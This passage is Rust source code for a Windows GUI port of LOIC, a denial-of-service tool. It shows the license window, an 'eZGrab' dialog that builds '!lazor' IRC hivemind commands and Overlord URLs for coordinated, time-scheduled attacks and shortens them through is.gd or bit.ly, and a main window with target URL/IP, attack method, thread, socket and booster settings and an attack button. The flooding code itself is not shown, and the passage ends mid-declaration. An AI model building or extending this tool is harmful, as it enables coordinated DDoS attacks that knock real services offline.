        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: w::CS_HREDRAW | w::CS_VREDRAW,
        lpfnWndProc: Some(eula_proc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: if big_icon != 0 {
            big_icon
        } else {
            unsafe { w::LoadIconW(0, w::IDI_APPLICATION as *const u16) }
        },
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: white_brush,
        lpszMenuName: std::ptr::null(),
        lpszClassName: class_name.as_ptr(),
        hIconSm: 0,
    };
    unsafe { w::RegisterClassExW(&wc) };
    let style = w::WS_OVERLAPPEDWINDOW;
    let mut rc = w::RECT { left: 0, top: 0, right: 564, bottom: 542 };
    unsafe { w::AdjustWindowRectEx(&mut rc, style, 0, 0) };
    let ww = rc.right - rc.left;
    let wh = rc.bottom - rc.top;
    let screen_w = unsafe { w::GetSystemMetrics(w::SM_CXSCREEN) };
    let screen_h = unsafe { w::GetSystemMetrics(w::SM_CYSCREEN) };
    let title = w::wide("Newfag's Low Orbit Ion Cannon End User License Agreement (EULA)");
    let hwnd = unsafe {
        w::CreateWindowExW(
            0,
            class_name.as_ptr(),
            title.as_ptr(),
            style | w::WS_VISIBLE,
            (screen_w - ww) / 2,
            (screen_h - wh) / 2,
            ww,
            wh,
            0,
            0,
            inst,
            std::ptr::null_mut(),
        )
    };
    if hwnd == 0 {
        unsafe {
            w::DeleteObject(white_brush);
            w::DeleteObject(font);
        }
        return false;
    }
    let edit_class = w::wide("EDIT");
    let button_class = w::wide("BUTTON");
    let eula_text = w::wide(EULA_TEXT);
    let accept_text = w::wide("&Accept");
    let decline_text = w::wide("&Decline");
    let check_text = w::wide("I have read and &understood the terms of this agreement");
    let (edit, check, accept, decline) = unsafe {
        let edit = w::CreateWindowExW(
            0, edit_class.as_ptr(), eula_text.as_ptr(),
            w::WS_CHILD | w::WS_VISIBLE | w::WS_VSCROLL | w::WS_TABSTOP
                | w::ES_MULTILINE | w::ES_READONLY | w::ES_AUTOVSCROLL,
            1, 0, 563, 510, hwnd, ID_EULA_TEXT as isize, inst, std::ptr::null_mut(),
        );
        let check = w::CreateWindowExW(
            0, button_class.as_ptr(), check_text.as_ptr(),
            w::WS_CHILD | w::WS_VISIBLE | w::WS_TABSTOP | w::BS_AUTOCHECKBOX,
            12, 519, 320, 18, hwnd, ID_EULA_CHECK as isize, inst, std::ptr::null_mut(),
        );
        let accept = w::CreateWindowExW(
            0, button_class.as_ptr(), accept_text.as_ptr(),
            w::WS_CHILD | w::WS_VISIBLE | w::WS_TABSTOP | w::BS_PUSHBUTTON | w::WS_DISABLED,
            400, 515, 75, 23, hwnd, ID_EULA_ACCEPT as isize, inst, std::ptr::null_mut(),
        );
        let decline = w::CreateWindowExW(
            0, button_class.as_ptr(), decline_text.as_ptr(),
            w::WS_CHILD | w::WS_VISIBLE | w::WS_TABSTOP | w::BS_PUSHBUTTON,
            481, 515, 75, 23, hwnd, ID_EULA_DECLINE as isize, inst, std::ptr::null_mut(),
        );
        for h in [edit, check, accept, decline] {
            w::SendMessageW(h, w::WM_SETFONT, font as w::WPARAM, 1);
        }
        (edit, check, accept, decline)
    };
    let _ = (edit, decline);
    let mut state = Box::new(EulaState { accepted: false, check, accept, white_brush });
    unsafe {
        w::SetWindowLongPtrW(hwnd, w::GWLP_USERDATA, (&mut *state as *mut EulaState) as isize);
    }
    let mut msg: w::MSG = unsafe { std::mem::zeroed() };
    while unsafe { w::GetMessageW(&mut msg, 0, 0, 0) } > 0 {
        unsafe {
            w::TranslateMessage(&msg);
            w::DispatchMessageW(&msg);
        }
    }
    let accepted = state.accepted;
    unsafe {
        w::DeleteObject(font);
        w::DeleteObject(white_brush);
    }
    accepted
}

// ---- EZGrab dialog (F10) ---------------------------------------------------

const ID_EZRAB: i32 = 401;
const ID_EZ_HIVE: i32 = 402;
const ID_EZ_DATE: i32 = 403;
const ID_EZ_OV: i32 = 404;
const ID_EZ_UPDATE: i32 = 405;
const ID_EZ_SHORTEN: i32 = 406;
const ID_EZ_BITLY: i32 = 407;
const ID_EZ_ISGD: i32 = 408;
const ID_EZ_CANCEL: i32 = 409;
const ID_EZ_OV_ORIG: i32 = 410;

struct EzState {
    app: *const App,
    edit_date: isize,
    edit_ov: isize,
    original_overlord: String,
}

unsafe extern "system" fn ezgrab_proc(
    hwnd: isize,
    msg: u32,
    wparam: w::WPARAM,
    lparam: w::LPARAM,
) -> w::LRESULT {
    match msg {
        w::WM_COMMAND => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let st = &*(ptr as *const EzState);
                let id = (wparam & 0xFFFF) as i32;
                let code = ((wparam >> 16) & 0xFFFF) as u16;
                if code == w::BN_CLICKED {
                    match id {
                        ID_EZ_UPDATE => {
                            let date = w::window_text(st.edit_date);
                            if !date.is_empty() {
                                let new_ov = format!(
                                    "{}&@time={}@",
                                    st.original_overlord,
                                    date.trim()
                                );
                                w::set_window_text(st.edit_ov, &new_ov);
                            }
                        }
                        ID_EZ_SHORTEN => {
                            let ov = w::window_text(st.edit_ov);
                            let isgd = w::is_checked(w::GetDlgItem(hwnd, ID_EZ_ISGD));
                            let base = if isgd {
                                "http://is.gd/create.php?longurl="
                            } else {
                                "http://bit.ly/?u="
                            };
                            let url = format!("{}{}", base, percent_encode(&ov));
                            let op = w::wide("open");
                            let file = w::wide(&url);
                            w::ShellExecuteW(
                                hwnd, op.as_ptr(), file.as_ptr(),
                                std::ptr::null(), std::ptr::null(), w::SW_SHOWNORMAL,
                            );
                        }
                        ID_EZ_CANCEL => {
                            w::DestroyWindow(hwnd);
                        }
                        _ => {}
                    }
                }
            }
            0
        }
        w::WM_DRAWITEM => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 && lparam != 0 {
                let st = &*(ptr as *const EzState);
                let app = &*st.app;
                let dis = &*(lparam as *const w::DRAWITEMSTRUCT);
                draw_button(app, dis);
                1
            } else {
                0
            }
        }
        w::WM_CTLCOLOREDIT | w::WM_CTLCOLORSTATIC | w::WM_CTLCOLORBTN | w::WM_CTLCOLORLISTBOX => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let st = &*(ptr as *const EzState);
                let app = &*st.app;
                color_ctl(app, wparam as isize, lparam as isize)
            } else {
                w::DefWindowProcW(hwnd, msg, wparam, lparam)
            }
        }
        w::WM_CLOSE => {
            w::DestroyWindow(hwnd);
            0
        }
        _ => w::DefWindowProcW(hwnd, msg, wparam, lparam),
    }
}

fn open_ezgrab(app: &mut App) {
    let inst = unsafe { w::GetModuleHandleW(std::ptr::null()) };
    let class_name = w::wide("LOIC_EZGRAB_CLASS");
    let wc = w::WNDCLASSEXW {
        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: w::CS_HREDRAW | w::CS_VREDRAW,
        lpfnWndProc: Some(ezgrab_proc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: 0,
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: app.bg_brush,
        lpszMenuName: std::ptr::null(),
        lpszClassName: class_name.as_ptr(),
        hIconSm: 0,
    };
    unsafe { w::RegisterClassExW(&wc) };
    let method = method_hive_name(method_index(app));
    let ip = w::window_text(ctrl(app, ID_IP));
    let url = w::window_text(ctrl(app, ID_URL));
    let hivemind = format!(
        "!lazor targetip={} targethost={}default timeout={} subsite={} message={} port={} method={} threads={} wait={} random={} speed={} sockspthread={} useget={} usegzip={} start",
        ip,
        url,
        w::window_text(ctrl(app, ID_TIMEOUT)),
        percent_encode(&w::window_text(ctrl(app, ID_SUBSITE))),
        percent_encode(&w::window_text(ctrl(app, ID_DATA))),
        w::window_text(ctrl(app, ID_PORT)),
        method,
        w::window_text(ctrl(app, ID_THREADS)),
        check_on(app, ID_WAIT),
        (check_on(app, ID_RANDOM) && matches!(method_index(app), 2 | 4 | 5))
            || (check_on(app, ID_MSGRANDOM) && matches!(method_index(app), 0 | 1 | 6)),
        w::trackbar_pos(ctrl(app, ID_SPEED)),
        w::window_text(ctrl(app, ID_SLSP)),
        check_on(app, ID_USEGET),
        check_on(app, ID_USEGZIP),
    );
    let overlord = format!(
        "http://hive.mind/go?@targetip={}@&@targethost={}@&@timeout={}@&@subsite={}@&@message={}@&@port={}@&@method={}@&@threads={}@&@wait={}@&@random={}@&@speed={}@&@sockspthread={}@&@useget={}@&@usegzip={}@",
        ip,
        url,
        w::window_text(ctrl(app, ID_TIMEOUT)),
        w::window_text(ctrl(app, ID_SUBSITE)),
        w::window_text(ctrl(app, ID_DATA)),
        w::window_text(ctrl(app, ID_PORT)),
        method,
        w::window_text(ctrl(app, ID_THREADS)),
        check_on(app, ID_WAIT),
        (check_on(app, ID_RANDOM) && matches!(method_index(app), 2 | 4 | 5))
            || (check_on(app, ID_MSGRANDOM) && matches!(method_index(app), 0 | 1 | 6)),
        w::trackbar_pos(ctrl(app, ID_SPEED)),
        w::window_text(ctrl(app, ID_SLSP)),
        check_on(app, ID_USEGET),
        check_on(app, ID_USEGZIP),
    );
    let mut rc = w::RECT { left: 0, top: 0, right: 435, bottom: 279 };
    let style = w::WS_OVERLAPPEDWINDOW & !w::WS_MAXIMIZEBOX;
    unsafe { w::AdjustWindowRectEx(&mut rc, style, 0, 0) };
    let ww = rc.right - rc.left;
    let wh = rc.bottom - rc.top;
    let screen_w = unsafe { w::GetSystemMetrics(w::SM_CXSCREEN) };
    let screen_h = unsafe { w::GetSystemMetrics(w::SM_CYSCREEN) };
    let title = w::wide("HiveMind / Overlord eZGrab");
    let hwnd = unsafe {
        w::CreateWindowExW(
            0, class_name.as_ptr(), title.as_ptr(), style | w::WS_VISIBLE,
            (screen_w - ww) / 2, (screen_h - wh) / 2, ww, wh,
            0, 0, inst, std::ptr::null_mut(),
        )
    };
    if hwnd == 0 {
        return;
    }
    let app_ptr: *const App = app as *const App;
    let mut b = Builder { inst, controls: HashMap::new() };
    let gb1 = b.group(hwnd, "IRC Hivemind", 0, ID_EZRAB, 12, 12, 411, 52);
    unsafe { w::SetWindowLongPtrW(gb1, w::GWLP_USERDATA, app_ptr as isize) };
    let gb2 = b.group(hwnd, "OverLord", 0, 0, 12, 77, 411, 154);
    unsafe { w::SetWindowLongPtrW(gb2, w::GWLP_USERDATA, app_ptr as isize) };
    let ts = w::ES_AUTOHSCROLL | w::WS_TABSTOP;
    b.add(gb1, "EDIT", &hivemind, ts, ID_EZ_HIVE, 15, 19, 380, 20, app.font_label);
    let lbl = b.add(
        gb2, "STATIC", "Attacktime in UTC (leave empty if none):",
        w::SS_LEFT, 0, 12, 19, 201, 20, app.font_label,
    );
    let _ = lbl;
    let date = b.add(
        gb2, "EDIT", "2010/05/25 18:00",
        ts | w::ES_CENTER, ID_EZ_DATE, 222, 19, 105, 20, app.font_label,
    );
    let ov = b.add(
        gb2, "EDIT", &overlord, ts, ID_EZ_OV, 15, 52, 380, 20, app.font_label,
    );
    let btn_upd = b.add(gb2, "BUTTON", "Update", w::BS_OWNERDRAW, ID_EZ_UPDATE, 340, 19, 55, 22, app.font_label);
    let _ = btn_upd;
    let btn_short = b.add(
        gb2, "BUTTON", "Make tiny", w::BS_OWNERDRAW, ID_EZ_SHORTEN, 154, 109, 127, 31,
        app.font_attack,
    );
    let _ = btn_short;
    let rb1 = b.add(gb2, "BUTTON", "is.gd", w::BS_AUTORADIOBUTTON | w::WS_GROUP | w::WS_TABSTOP, ID_EZ_ISGD, 103, 82, 48, 18, app.font_label);
    w::set_checked(rb1, true);
    let _ = b.add(gb2, "BUTTON", "bit.ly", w::BS_AUTORADIOBUTTON | w::WS_TABSTOP, ID_EZ_BITLY, 261, 82, 47, 18, app.font_label);
    let _ = b.add(hwnd, "BUTTON", "GTFO", w::BS_OWNERDRAW, ID_EZ_CANCEL, 190, 246, 55, 22, app.font_label);
    let _ = (ID_EZ_OV_ORIG, gb1);
    // Direct labels on dialogs are drawn in LightBlue via forwarded CTLCOLOR messages.
    let state = Box::new(EzState { app: app_ptr, edit_date: date, edit_ov: ov, original_overlord: overlord });
    unsafe {
        w::SetWindowLongPtrW(hwnd, w::GWLP_USERDATA, Box::into_raw(state) as isize);
    }
}

// ---- main UI ---------------------------------------------------------------

fn eula_dir() -> PathBuf {
    let base = std::env::var("APPDATA").unwrap_or_else(|_| ".".into());
    PathBuf::from(base).join("LOIC-RS")
}

fn eula_path() -> PathBuf {
    eula_dir().join("eula.accepted")
}

fn konami_path() -> PathBuf {
    eula_dir().join("konami")
}

fn save_konami() {
    let p = konami_path();
    if let Some(parent) = p.parent() {
        let _ = fs::create_dir_all(parent);
    }
    let _ = fs::write(p, "1");
}

fn ensure_eula(hidden: bool) -> bool {
    let path = eula_path();
    if path.exists() || hidden {
        return true;
    }
    if !run_eula_dialog() {
        return false;
    }
    if let Some(parent) = path.parent() {
        let _ = fs::create_dir_all(parent);
    }
    let _ = fs::write(path, "accepted");
    true
}

fn build_ui(app: &mut App, inst: isize) {
    let mut b = Builder { inst, controls: HashMap::new() };
    let f = app.font_label;
    let main = app.hwnd;

    // Group boxes.
    let gb1 = b.group(main, "1. Targets", 0, 0, 212, 62, 844, 212);
    let gb2 = b.group(main, "2. Attack options", 0, 0, 212, 280, 844, 190);
    let gb3 = b.group(main, "3. Ready?", 0, 0, 212, 476, 280, 88);
    let gb4 = b.group(main, "Output", 0, 0, 500, 476, 556, 88);
    let gb5 = b.group(main, "Attack status", 0, 0, 212, 570, 844, 76);
    for g in [gb1, gb2, gb3, gb4, gb5] {
        unsafe { w::SetWindowLongPtrW(g, w::GWLP_USERDATA, app as *mut App as isize) };
    }

    // Top strip: HiveMind / OverLord.
    let _ = b.add(
        main, "BUTTON", "Manual Mode",
        w::BS_OWNERDRAW | w::WS_TABSTOP | w::WS_GROUP, ID_HIVE_OFF, 212, 12, 104, 18, f,
    );
    let _ = b.add(
        main, "BUTTON", "IRC (HiveMind)",
        w::BS_OWNERDRAW | w::WS_TABSTOP, ID_HIVE_ON, 320, 12, 124, 18, f,
    );
    let _ = b.add(
        main, "BUTTON", "DAMN OverLord",
        w::BS_OWNERDRAW | w::WS_TABSTOP, ID_OL_ON, 320, 34, 124, 18, f,
    );
    let _ = b.add(main, "STATIC", "IRC server", w::SS_LEFT, 0, 502, 1, 58, 16, f);
    let _ = b.add(main, "EDIT", "", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_HIVE_SERVER, 505, 14, 107, 22, f);
    let _ = b.add(main, "STATIC", "Port", w::SS_LEFT, 0, 615, 1, 26, 16, f);
    let _ = b.add(main, "EDIT", "6667", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_HIVE_PORT, 618, 14, 53, 22, f);
    let _ = b.add(main, "STATIC", "Channel", w::SS_LEFT, 0, 674, 1, 46, 16, f);
    let _ = b.add(main, "EDIT", "#loic", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_HIVE_CHANNEL, 677, 14, 77, 22, f);
    let _ = b.add(main, "STATIC", "Disconnected.", w::SS_LEFT, ID_IRC_STATUS, 760, 17, 190, 16, f);
    let _ = b.add(main, "STATIC", "OL URL", w::SS_LEFT, 0, 450, 41, 48, 16, f);
    let _ = b.add(main, "EDIT", "", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_OL_URL, 505, 38, 107, 22, f);
    let _ = b.add(main, "STATIC", "Interval:", w::SS_LEFT, 0, 680, 42, 45, 16, f);
    let _ = b.add(main, "EDIT", "30", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_OL_TIME, 727, 38, 27, 22, f);
    let _ = b.add(main, "STATIC", "Disconnected.", w::SS_LEFT, ID_OL_STATUS, 760, 41, 190, 16, f);
    let _ = b.add(
        main, "BUTTON", "Up?", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_OL_UP, 626, 39, 45, 18, f,
    );

    // Group 1: targets.
    let _ = b.add(gb1, "STATIC", "URL", w::SS_RIGHT, 0, 6, 20, 30, 16, f);
    let _ = b.add(gb1, "EDIT", "", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_URL, 40, 17, 250, 22, f);
    let _ = b.add(gb1, "STATIC", "IP", w::SS_RIGHT, 0, 294, 20, 18, 16, f);
    let _ = b.add(gb1, "EDIT", "", w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_IP, 316, 17, 138, 22, f);
    let _ = b.add(gb1, "STATIC", "Port", w::SS_RIGHT, 0, 458, 20, 32, 16, f);
    let _ = b.add(gb1, "EDIT", "80", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_PORT, 494, 17, 48, 22, f);
    let _ = b.add(gb1, "STATIC", "Method", w::SS_RIGHT, 0, 546, 20, 48, 16, f);
    let combo_style = w::CBS_DROPDOWNLIST
        | w::CBS_OWNERDRAWFIXED
        | w::CBS_HASSTRINGS
        | w::WS_TABSTOP
        | w::WS_VSCROLL;
    // For a CBS_DROPDOWNLIST the CreateWindow height is the full dropped
    // height (closed height + list), so size each combo to fit its items.
    let method_combo = b.add(gb1, "COMBOBOX", "", combo_style, ID_METHOD, 598, 16, 128, 26 + 7 * 22, f);
    for m in METHODS {
        w::combo_add_string(method_combo, m);
    }
    w::combo_set_selection(method_combo, 0);

    let _ = b.add(gb1, "STATIC", "Power", w::SS_RIGHT, 0, 6, 48, 42, 16, f);
    let power_combo = b.add(gb1, "COMBOBOX", "", combo_style, ID_POWER, 50, 44, 86, 26 + 3 * 22, f);
    for p in POWERS {
        w::combo_add_string(power_combo, p);
    }
    w::combo_set_selection(power_combo, 0);
    let _ = b.add(gb1, "STATIC", "Booster", w::SS_RIGHT, 0, 140, 48, 50, 16, f);
    let boosters = discover_boosters();
    let booster_h = 26 + 22 * boosters.len().max(1) as i32;
    let booster_combo = b.add(gb1, "COMBOBOX", "", combo_style, ID_BOOSTER, 192, 44, 162, booster_h, f);
    for name in &boosters {
        w::combo_add_string(booster_combo, name);
    }
    let generic = boosters
        .iter()
        .position(|n| n.eq_ignore_ascii_case("GenericBoost.hoic"))
        .unwrap_or(0);
    w::combo_set_selection(booster_combo, generic);
    // Owner-draw fixed combos default to zero item height; set both the
    // closed selection height and the dropdown list item height explicitly.
    for c in [method_combo, power_combo, booster_combo] {
        unsafe {
            w::SendMessageW(c, w::CB_SETITEMHEIGHT, 0, 22);
            w::SendMessageW(c, w::CB_SETITEMHEIGHT, usize::MAX, 20);
        }
    }
    let _ = b.add(gb1, "BUTTON", "Add target", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_ADD_TARGET, 362, 43, 92, 26, f);
    let _ = b.add(gb1, "BUTTON", "Remove", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_REM_TARGET, 460, 43, 74, 26, f);
    let _ = b.add(gb1, "BUTTON", "Clear", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_CLEAR_TARGETS, 540, 43, 64, 26, f);
    let _ = b.add(gb1, "STATIC", "Attack fires every row below.", w::SS_LEFT, ID_HINT, 612, 49, 224, 16, f);
    let list_style = w::WS_VSCROLL
        | w::WS_BORDER
        | w::WS_TABSTOP
        | w::LBS_NOTIFY
        | w::LBS_NOINTEGRALHEIGHT;
    let _ = b.add(gb1, "LISTBOX", "", list_style, ID_TARGET_LIST, 6, 78, 832, 126, app.font_list);

    // Group 2: attack options.
    let _ = b.add(gb2, "STATIC", "Timeout", w::SS_CENTER, 0, 6, 16, 50, 16, f);
    let _ = b.add(gb2, "EDIT", "30", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_TIMEOUT, 6, 34, 50, 22, f);
    let _ = b.add(gb2, "STATIC", "HTTP Subsite", w::SS_CENTER, 0, 62, 16, 110, 16, f);
    let _ = b.add(gb2, "EDIT", "/", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_SUBSITE, 62, 34, 250, 22, f);
    let _ = b.add(gb2, "BUTTON", "Append random chars to the URL", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_RANDOM, 326, 36, 212, 18, f);
    let _ = b.add(gb2, "STATIC", "TCP / UDP message", w::SS_CENTER, 0, 548, 16, 200, 16, f);
    let _ = b.add(gb2, "EDIT", "U dun goofed", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_DATA, 548, 34, 286, 22, f);

    let _ = b.add(gb2, "STATIC", "Threads", w::SS_CENTER, 0, 6, 62, 60, 16, f);
    let _ = b.add(gb2, "EDIT", "10", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_THREADS, 6, 80, 60, 22, f);
    let _ = b.add(gb2, "STATIC", "Sockets / Thread", w::SS_CENTER, 0, 74, 62, 96, 16, f);
    let _ = b.add(gb2, "EDIT", "25", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_SLSP, 80, 80, 60, 22, f);
    let _ = b.add(gb2, "BUTTON", "Wait for reply", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_WAIT, 150, 82, 112, 18, f);
    let _ = b.add(gb2, "BUTTON", "Append random chars to the message", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_MSGRANDOM, 274, 82, 232, 18, f);
    let _ = b.add(gb2, "BUTTON", "use GET", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_USEGET, 516, 66, 76, 18, f);
    let _ = b.add(gb2, "BUTTON", "use gZip", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_USEGZIP, 516, 86, 76, 18, f);
    let _ = b.add(gb2, "BUTTON", "TLS (HTTPS)", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_TLS, 598, 66, 100, 18, f);
    let _ = b.add(gb2, "BUTTON", "IPv6", w::BS_OWNERDRAW | w::WS_TABSTOP, ID_IPV6, 598, 86, 64, 18, f);

    let speed = b.add(
        gb2, "msctls_trackbar32", "",
        w::TBS_HORZ | w::TBS_AUTOTICKS | w::WS_TABSTOP | w::WS_CLIPSIBLINGS,
        ID_SPEED, 6, 112, 420, 34, 0,
    );
    unsafe {
        w::SendMessageW(speed, w::TBM_SETRANGEMIN, 0, 0);
        w::SendMessageW(speed, w::TBM_SETRANGEMAX, 1, 50);
        w::SendMessageW(speed, w::TBM_SETTICFREQ, 1, 0);
        w::SendMessageW(speed, w::TBM_SETPOS, 1, 0);
    }
    let _ = b.add_ex(
        gb2, "LOIC_LABEL", "<= faster     Speed     slower =>",
        0, w::WS_EX_TRANSPARENT, ID_SPEED_LABEL, 6, 146, 420, 16, f,
    );
    unsafe {
        let sl = *b.controls.get(&ID_SPEED_LABEL).unwrap();
        w::SetWindowLongPtrW(sl, w::GWLP_USERDATA, app as *mut App as isize);
        w::SetWindowPos(sl, w::HWND_TOP, 0, 0, 0, 0, w::SWP_NOMOVE | w::SWP_NOSIZE | w::SWP_NOACTIVATE);
    }
    let _ = b.add(gb2, "STATIC", "Rate limit", w::SS_CENTER, 0, 436, 112, 70, 16, f);
    let _ = b.add(gb2, "EDIT", "0", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_RATE_LIMIT, 436, 130, 64, 22, f);
    let _ = b.add(gb2, "STATIC", "Jitter (ms)", w::SS_CENTER, 0, 508, 112, 70, 16, f);
    let _ = b.add(gb2, "EDIT", "0", w::ES_CENTER | w::ES_AUTOHSCROLL | w::WS_TABSTOP, ID_JITTER, 508, 130, 64, 22, f);
    let _ = b.add(
        gb2, "STATIC",
        "Power = 1 / 2 / 4 sockets per HTTP worker.\r\nBooster applies to HTTP + Booster rows.",
        w::SS_LEFT, 0, 586, 122, 250, 34, f,
    );

    // Group 3: attack button.
    let _ = b.add(gb3, "BUTTON", ATTACK_TEXT, w::BS_OWNERDRAW | w::WS_TABSTOP, ID_ATTACK, 6, 18, 268, 56, app.font_attack);

    // Group 4: output / battle status.
    let _ = b.add(gb4, "STATIC", "TOTAL OUTPUT", w::SS_LEFT, 0, 14, 14, 140, 16, f);
    let _ = b.add(gb4, "STATIC", "0 bytes", w::SS_LEFT, ID_OUTPUT_VALUE, 14, 32, 300, 42, app.font_output);
    let _ = b.add(gb4, "STATIC", "STANDING BY", w::SS_RIGHT | w::SS_CENTERIMAGE, ID_BATTLE_STATUS, 330, 32, 212, 34, app.font_status);

    // Group 5: attack status.
    let stats = [
        (ID_STAT_IDLE, "Idle"),
        (ID_STAT_CONNECTING, "Connecting"),
        (ID_STAT_REQUESTING, "Requesting"),
        (ID_STAT_DOWNLOADING, "Downloading"),
        (ID_STAT_DOWNLOADED, "Downloaded"),
        (ID_STAT_REQUESTED, "Requested"),
        (ID_STAT_FAILED, "Failed"),
    ];
    for (i, &(_id, label)) in stats.iter().enumerate() {
        let x = 6 + i as i32 * 118;
        let _ = b.add(gb5, "STATIC", label, w::SS_CENTER | w::SS_CENTERIMAGE, 0, x, 16, 118, 24, f);
    }
    let _ = b.add(gb5, "STATIC", "", w::SS_CENTERIMAGE, ID_SEP_STATUS, 6, 40, 832, 1, f);
    for (i, &(id, _label)) in stats.iter().enumerate() {
        let x = 6 + i as i32 * 118;
        let _ = b.add(gb5, "STATIC", "", w::SS_CENTER | w::SS_CENTERIMAGE, id, x, 41, 118, 24, f);
    }

    app.controls = b.controls;
    update_controls_for_method(app, 0);
    refresh_target_list(app);
}

struct MainWindow {
    hwnd: isize,
    app: Box<App>,
}

impl Drop for MainWindow {
    fn drop(&mut self) {
        for a in self.app.attacks.drain(..) {
            let mut a = a;
            a.stop();
        }
        if let Some(mut h) = self.app.hoic_attack.take() {
            h.stop();
        }
        if let Some(h) = self.app.irc.take() {
            h.stop.store(true, Ordering::Relaxed);
        }
        self.app.overlord.enabled = false;
        self.app.overlord.rx = None;
        unsafe {
            for h in [
                self.app.bg_brush,
                self.app.edit_brush,
                self.app.list_brush,
                self.app.btn_brush,
                self.app.azure_brush,
                self.app.blue_brush,
                self.app.shadow_brush,
                self.app.highlight_brush,
                self.app.btn_shadow_brush,
                self.app.black_brush,
                self.app.font_label,
                self.app.font_attack,
                self.app.font_list,
                self.app.font_output,
                self.app.font_status,
            ] {
                w::DeleteObject(h);
            }
        }
    }
}

pub fn run(hidden: bool, hive: bool, irc_server: &str, irc_port: &str, irc_channel: &str) {
    if !ensure_eula(hidden) {
        return;
    }
    unsafe {
        let icc = w::INITCOMMONCONTROLSEX {
            dwSize: std::mem::size_of::<w::INITCOMMONCONTROLSEX>() as u32,
            dwICC: w::ICC_BAR_CLASSES | w::ICC_STANDARD_CLASSES,
        };
        w::InitCommonControlsEx(&icc);
    }
    let inst = unsafe { w::GetModuleHandleW(std::ptr::null()) };
    let class_name = w::wide("LOIC_UNIFIED_WINDOW");
    let group_class = w::wide("LOIC_GROUPBOX");
    let label_class = w::wide("LOIC_LABEL");

    let bg_brush = unsafe { w::CreateSolidBrush(w::rgb(12, 24, 32)) };
    let edit_brush = unsafe { w::CreateSolidBrush(w::rgb(24, 48, 64)) };
    let list_brush = unsafe { w::CreateSolidBrush(w::rgb(6, 14, 20)) };
    let btn_brush = unsafe { w::CreateSolidBrush(w::rgb(32, 64, 96)) };
    let azure_brush = unsafe { w::CreateSolidBrush(w::rgb(240, 255, 255)) };
    let blue_brush = unsafe { w::CreateSolidBrush(w::rgb(86, 150, 192)) };
    let shadow_brush = unsafe { w::CreateSolidBrush(w::rgb(9, 16, 21)) };
    let highlight_brush = unsafe { w::CreateSolidBrush(w::rgb(112, 159, 207)) };
    let btn_shadow_brush = unsafe { w::CreateSolidBrush(w::rgb(11, 21, 32)) };
    let black_brush = unsafe { w::CreateSolidBrush(w::rgb(0, 0, 0)) };

    let ui_font = w::wide("Segoe UI");
    let mono_font = w::wide("Consolas");
    let make_font = |face: &[u16], height: i32, weight: i32, italic: u32| unsafe {
        w::CreateFontW(
            height, 0, 0, 0, weight, italic, 0, 0, w::DEFAULT_CHARSET, 0, 0,
            w::CLEARTYPE_QUALITY, w::FF_DONTCARE, face.as_ptr(),
        )
    };
    let font_label = make_font(&ui_font, -12, w::FW_NORMAL, 0);
    let font_attack = make_font(&ui_font, -17, w::FW_NORMAL, 0);
    let font_list = make_font(&mono_font, -12, w::FW_NORMAL, 0);
    let font_output = make_font(&ui_font, -24, w::FW_BOLD, 0);
    let font_status = make_font(&ui_font, -15, w::FW_BOLD, 0);

    let big_icon = load_icon(0);
    let small_icon = load_icon(3);
    let wc = w::WNDCLASSEXW {
        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: w::CS_HREDRAW | w::CS_VREDRAW,
        lpfnWndProc: Some(wndproc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: if big_icon != 0 {
            big_icon
        } else {
            unsafe { w::LoadIconW(0, w::IDI_APPLICATION as *const u16) }
        },
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: bg_brush,
        lpszMenuName: std::ptr::null(),
        lpszClassName: class_name.as_ptr(),
        hIconSm: small_icon,
    };
    unsafe { w::RegisterClassExW(&wc) };

    let gbc = w::WNDCLASSEXW {
        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: 0,
        lpfnWndProc: Some(group_proc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: 0,
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: bg_brush,
        lpszMenuName: std::ptr::null(),
        lpszClassName: group_class.as_ptr(),
        hIconSm: 0,
    };
    unsafe { w::RegisterClassExW(&gbc) };

    let lbc = w::WNDCLASSEXW {
